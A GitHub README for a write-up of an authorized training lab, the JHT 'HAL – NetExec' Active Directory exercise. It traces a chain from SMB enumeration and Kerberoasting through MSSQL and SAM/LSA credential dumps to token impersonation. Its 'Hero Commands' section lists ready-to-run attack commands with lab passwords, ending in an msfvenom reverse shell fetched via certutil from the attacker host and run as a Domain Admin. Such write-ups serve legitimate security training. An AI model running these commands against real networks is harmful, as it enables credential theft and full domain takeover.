<div align="center">

<img src="assets/screenshots/01-original-live-session.png" alt="Original live Kali terminal from the JHT HAL NetExec lab showing NetExec output against FS01" width="920"/>

# HAL – NetExec — JHT Walkthrough

**SMB enumeration → BloodHound → Kerberoasting → MSSQL → FS01 administrator → Domain Admin impersonation → callback**

[![Platform](https://img.shields.io/badge/PLATFORM-Just%20Hacking%20Training-7c3aed?style=for-the-badge)](https://www.justhacking.com/hackalong/hal-netexec/)
[![Lab](https://img.shields.io/badge/LAB-HAL%20NetExec-f59e0b?style=for-the-badge)](https://learn.justhacking.com/courses/b6ce7e4c-5748-4272-b776-c400481791f6)
[![Domain](https://img.shields.io/badge/DOMAIN-netexec.lab-0ea5e9?style=for-the-badge)](#)
[![Progress](https://img.shields.io/badge/PROGRESS-26%20of%2026%20%C2%B7%20callback%20as%20Domain%20Admin-22c55e?style=for-the-badge)](#lesson-status)
[![Author](https://img.shields.io/badge/AUTHOR-Sharat%20S%20Unnithan-111827?style=for-the-badge&logo=github)](https://github.com/SHARAT-S-UNNITHAN)

**Domain:** `netexec.lab` · **DC01:** `10.1.91.233` · **FS01:** `10.1.131.22` · **SQL01:** `10.1.175.26`  
**Attacker:** Kali Linux VPN `10.200.154.2`  
**Dates:** 2026-12-30 (lessons 1–20 + first LSA capture) · 2026-12-31 (live lessons 21–26)  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN)

[📖 Full Walkthrough](WALKTHROUGH.md) · [🚀 Live Continuation Log](CONTINUATION.md) · [🧭 Reproduction Guide](Guide.md) · [✅ Answers](answers.txt) · [📄 Plain-text Walkthrough](HAL-NetExec_Walkthrough.txt) · [🗂 Evidence](evidence/)

</div>

---

> **Lab-only data:** every account, password, hash, and BloodHound export in this repository belongs to an isolated, authorized JHT training lab. Do not reuse them anywhere else.

## Answers at a Glance

| Lesson | Question | Answer | Source |
|---:|---|---|---|
| 14 | Which user is Kerberoastable? | `sqlsvc` | BloodHound ZIP: `MSSQLSvc/fs01.netexec.lab:1433` |
| 16 | Cracked plaintext password? | `letme1n` | Hashcat mode 13100 |
| 18 | Non-default interesting database? | `users` | `enum_db` in `impacket-mssqlclient` |
| 18 | Table inside that database? | `credentials` | `SELECT name FROM sys.tables` |
| 18 | Newly compromised user? | `benjaminm` | Row in `users.dbo.credentials` |
| 19 | Domain group of the new user? | `FSAdmins` | LDAP `memberOf` and BloodHound `groups.json` |
| 21 | Username logged in from the domain controller? | `johna` | Live `--loggedon-users`: `NETEXEC\johna  logon_server: DC01`; live `--qwinsta`: RDP from `10.1.91.233`; High-integrity token ID 7; `whoami` as impersonated user = `netexec\johna` |

## Lesson Status

| Lessons | Status |
|---|---|
| 1–5 | Orientation and lab setup — complete |
| 6–10 | Host discovery, SMB shares, users, credential validation — complete |
| 11–13 | BloodHound startup, skipped DNS setup, data collection — complete |
| 14–20 | Kerberoasting, Hashcat, MSSQL, `benjaminm`, FS01 admin — complete |
| 21 | Impersonating an Admin — **complete**; live RDP session from DC01, token 7 impersonation as `johna` |
| 22–26 | Payload, listener, HTTP hosting, callback, win — **complete**; Metasploit session as `netexec\johna` in `Domain Admins` on `fs01` |

## Attack Path

```mermaid
flowchart LR
    A["johnh:plzsubscribe<br/>SMB user description"] --> B["FS01 shares<br/>Everyone · Secret"]
    B --> C["BloodHound collection<br/>33 cert templates · 1 CA"]
    C --> D["sqlsvc SPN<br/>MSSQLSvc/fs01.netexec.lab:1433"]
    D --> E["TGS-REP hash<br/>Kerberoast"]
    E --> F["hashcat -m 13100<br/>sqlsvc:letme1n"]
    F --> G["SQL01 MSSQL<br/>10.1.175.26:1433"]
    G --> H["users.dbo.credentials<br/>benjaminm:w5gzI6&xx%aBqZC^GZ"]
    H --> I["FSAdmins<br/>local admin on FS01"]
    I --> J["FS01 Pwn3d!<br/>SAM dumped"]
    J --> K["FS01 LSA secrets<br/>johna DCC2 cached credential"]
    K --> L["Live RDP session from DC01<br/>NETEXEC\\johna + token ID 7"]
    L --> M["msfvenom + HTTP + Metasploit<br/>impersonate token 7"]
    M --> N["Callback: fs01 as netexec\\johna<br/>Domain Admins · High integrity"]
    N --> O["Lesson 26: You win!"]
```

## Credentials Matrix

| User | Password | Access / Source |
|---|---|---|
| `johnh` | `plzsubscribe` | Domain user; password leaked in SMB `description` |
| `sqlsvc` | `letme1n` | Kerberoasted and cracked; valid MSSQL login on SQL01 |
| `benjaminm` | `w5gzI6&xx%aBqZC^GZ` | Plaintext in `users.dbo.credentials`; `FSAdmins`; local admin on FS01 |
| `johna` | Not recovered | Domain Admin; lesson 21 answer. Impersonated live via High-integrity token ID 7 (`-M impersonate -o TOKEN=7 EXEC=...`); callback landed as `netexec\johna` on `fs01` |

## Hosts

| Host | IP | Role | Notes |
|---|---|---|---|
| Kali | `10.200.154.2` | Attacker | NetExec, Impacket, Hashcat, BloodHound CE |
| DC01 | `10.1.91.233` | Domain Controller | DNS 53, LDAP 389, SMB 445; signing enabled; null auth enabled |
| FS01 | `10.1.131.22` | File Server | SMB 445; signing disabled; null auth enabled |
| SQL01 | `10.1.175.26` | SQL Server | MSSQL 1433; SQL Server 2016 / 2022 RTM 16.0.1000 |
| ADCS01 | `adcs01.netexec.lab` | Enterprise CA host | Named in BloodHound ADCS data; not in the original three-host map |

## BloodHound Findings

| Finding | Evidence |
|---|---|
| Domain Admins members | `johna`, `Administrator` |
| FSAdmins member | `benjaminm` |
| Kerberoastable accounts | `sqlsvc` (`MSSQLSvc/fs01.netexec.lab:1433`); `krbtgt` is disabled |
| FS01 local Administrators | `Administrator`, `NETEXEC\Domain Admins`, `NETEXEC\FSAdmins` |
| Sessions in ZIP | FS01, SQL01 and DC01 all have zero collected sessions (export captured before the RDP session appeared) |
| Live session found later | `NETEXEC\johna` RDP from `10.1.91.233` (DC01), session ID 2, Active; token ID 7 High integrity |
| FS01 cached domain credentials | `labadmin`, `benjaminm`, and `johna` DCC2 hashes in LSA secrets |
| LocalAdmins in ZIP | Not populated/null; live `net localgroup Administrators` shows `Domain Admins` and `FSAdmins` |
| ADCS | 33 templates, 1 Enterprise CA (`NETEXEC-ADCS01-CA@NETEXEC.LAB`) |
| ESC paths | **None confirmed.** 11 templates set `EnrolleeSuppliesSubject`, but none combine it with an auth EKU and a low-privileged `Enroll` ACE; Certipy was not run live |

## Screenshots

<table>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/01-original-live-session.png" alt="Original live desktop screenshot of the lab terminal during FS01 enumeration"/>
      <br/><sub><b>Original live session</b> — native desktop capture of the Kali terminal during FS01 enumeration.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/02-kerberoast-and-crack-rendered.png" alt="Rendered screenshot of the sqlsvc Kerberoast and Hashcat crack output"/>
      <br/><sub><b>Kerberoast → letme1n</b> — rendered from the saved transcript; not a native screen capture.</sub>
    </td>
  </tr>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/03-fs01-foothold-rendered.png" alt="Rendered screenshot of FS01 foothold, local Administrators, logged-on users and SAM dump"/>
      <br/><sub><b>Owning FS01</b> — `Pwn3d!`, local Administrators, initial logged-on check, SAM hashes.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/04-mssql-dump-rendered.png" alt="Rendered screenshot of SQL01 users database credentials table"/>
      <br/><sub><b>MSSQL data dump</b> — `users` database → `credentials` table → `benjaminm`.</sub>
    </td>
  </tr>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/06-johna-logon-and-impersonate-rendered.png" alt="Rendered screenshot of johna RDP session from DC01 and token impersonation as NETEXEC/johna"/>
      <br/><sub><b>Lesson 21 — Impersonating an Admin</b> — live `NETEXEC\johna` RDP from DC01, token ID 7, `whoami` → `netexec\johna`.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/08-payload-http-trigger-rendered.png" alt="Rendered screenshot of payload generation, HTTP download and impersonated execution trigger"/>
      <br/><sub><b>Lessons 22–24 — Payload, hosting, trigger</b> — `msfvenom`, HTTP GET from `10.1.131.22`, impersonated `certutil` execution.</sub>
    </td>
  </tr>
  <tr>
    <td width="50%" colspan="2" valign="top">
      <img src="assets/screenshots/07-callback-domain-admin-rendered.png" alt="Rendered screenshot of Metasploit callback as NETEXEC/johna with Domain Admins and High integrity"/>
      <br/><sub><b>Lessons 25–26 — Callback and win</b> — Metasploit shell session 1 from `10.1.131.22`, `whoami` = `netexec\johna`, `hostname` = `fs01`, `NETEXEC\Domain Admins`, High integrity.</sub>
    </td>
  </tr>
</table>

The native captures are labelled **original**. The remaining images are rendered from the saved raw transcripts and are labelled **rendered** so they are not mistaken for native screenshots.

## Key Findings

| # | Finding | Impact |
|---:|---|---|
| 1 | Password in SMB user description | Initial domain credentials without cracking |
| 2 | Over-permissive FS01 shares (`Secret`, `Everyone`) | Any domain user can read sensitive share names and `note.txt`; `benjaminm` gets write access |
| 3 | Weak Kerberoastable service password | `sqlsvc` TGS-REP cracked to `letme1n` |
| 4 | Plaintext credentials in SQL application database | `benjaminm` domain credentials recovered |
| 5 | `FSAdmins` is local admin on FS01 | `benjaminm` becomes local administrator on FS01 |
| 6 | Domain Admin RDP session (`johna`) exposed on FS01 | High-integrity token impersonation led to a reverse-shell callback as `netexec\johna` in `Domain Admins` |
| 7 | Cached Domain Admin credential (`johna` DCC2) left on FS01 | Offline cracking risk even when the admin is not logged on |
| 8 | ADCS surface reviewed offline | 33 templates and 1 CA; 11 set `EnrolleeSuppliesSubject` but none combine it with auth EKU + low-priv `Enroll`; no ESC confirmed without Certipy |

## Hero Commands

```bash
# Initial SMB discovery
nxc smb 10.1.91.233 10.1.131.22 10.1.175.26
nxc smb 10.1.91.233 -u '' -p '' --users
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --shares
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --share Secret --dir

# BloodHound and Kerberoasting
nxc ldap 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --bloodhound --collection All --dns-server 10.1.91.233
nxc ldap 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --kerberoasting ./kerberoastable.txt
hashcat -m 13100 kerberoastable.txt /usr/share/wordlists/rockyou.txt

# SQL01
nxc mssql 10.1.175.26 -u 'sqlsvc' -p 'letme1n'
impacket-mssqlclient netexec.lab/sqlsvc:letme1n@10.1.175.26 -windows-auth

# FS01
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ'
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -X 'net localgroup Administrators'
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --loggedon-users
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --sam
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --lsa

# Lesson 21 — johna RDP session from DC01 + token impersonation
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --loggedon-users
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --qwinsta
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -M impersonate
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -M impersonate -o 'TOKEN=7' 'EXEC=whoami'

# Lessons 22–26 — payload, HTTP hosting, Metasploit handler, callback
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.200.154.2 LPORT=4444 -f exe -o /tmp/hal-shell.exe
python3 -m http.server 8080 --directory /tmp
msfconsole -q -r /tmp/hal-handler2.rc
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -M impersonate -o 'TOKEN=7' \
  'EXEC=cmd.exe /c certutil -urlcache -split -f http://10.200.154.2:8080/hal-shell.exe C:\Windows\Temp\hal-shell.exe & C:\Windows\Temp\hal-shell.exe'
```

## References

- [JHT — HAL – NetExec](https://www.justhacking.com/hackalong/hal-netexec/)
- [JHT course — HAL – NetExec Training Lab](https://learn.justhacking.com/courses/b6ce7e4c-5748-4272-b776-c400481791f6)
- [John Hammond — How Hackers Compromise BIG Networks (with NetExec)](https://www.youtube.com/watch?v=3SQMZzb4CnM)
- [NetExec Wiki](https://www.netexec.wiki/)
- [BloodHound documentation](https://bloodhound.specterops.io/)

This repository contains original notes and captures. It does not redistribute JHT’s lesson screenshots or course text.
